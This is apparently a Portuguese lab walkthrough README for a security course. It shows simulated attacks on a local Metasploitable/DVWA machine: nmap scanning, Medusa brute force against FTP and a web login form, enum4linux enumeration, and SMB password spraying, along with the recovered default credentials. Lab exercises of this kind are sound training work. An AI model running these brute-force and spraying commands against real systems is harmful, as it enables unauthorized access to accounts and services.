# Executar-ataques-simulados-FTP-Web-e-SMB
Executar ataques simulados: força bruta em FTP, automação de tentativas em formulário web (DVWA) e password spraying em SMB com enumeração de usuários.


>>> FORÇA BRUTA EM FTP <<<

Primeiro realizamos a analise de portas abertas, no caso a enmeração:

Podemos utilizar o comando "nmap -sV 192.168.5.101/24" que realiza uma analise completar ou podemos especificar as portas utilizando o comando "nmap -sV -p 21,22,80,139,445 192.168.56.101".

Logo após podemos criar as wordlists, para usuários e senhas.

Podemos criar tanto com o comando "echo -e "user\nmsfadmin\nadmin\nroot" > users.txt e "echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

Quanto também criar com o editor "nano", no qual ficaria "nano users.txt e escrever todos os possíveis usuários" e "nano pass.txt e escrever todas as possíveis senhas"

Logo utilizamos o comando "medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6" para descobrir o login correto, entre todas as tentativas realizadas uma vai está descrita [SUCCESS].

Foi identificado para o acesso ao FTP o "usuário: msfadmin" e "password: msfadmin".



>>> ATAQUE WEB (DVWA) <<<

(http://192.168.56.101/dvwa/login.php)

Ao tentar se conectar e obter falha, podemos tentar o método de força bruta e aproveitar as nossas wordlists criadas.

Vamos utilizar o medusa para testar todas as combinações possíveis:

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6


Com isso descobrimos:
Login: admin
Password: password


>>> ATAQUE SMB <<<


Vamos começar a usar as técnicas de enumeração.

enum4linux -a 192.168.56.101 | tee enum4_output.txt

Com a coleta de dados feita, vamos criar uma wordlist com os usuários que apareceu.

Também atualizamos nossa wordlist de senha comas mais utilizadas ultimamente, onde vamos testar poucas senhas mas em grande quantidade de usuários, assim evitando ser bloqueado.


Utilizando o medusa com o seguinte comando:

"medusa -h 192.168.56.101 -U users.txt -P pass.txt -M smbnt -t 2 -T 50"

Conseguimos ter SUCESS no "user: msfadmin" e "Password: msfadmin".

Podemos acessar em:

"smbclient -L //192.168.56.101 -U" com o "usuário: msfadmin" e "senha: msfadmin".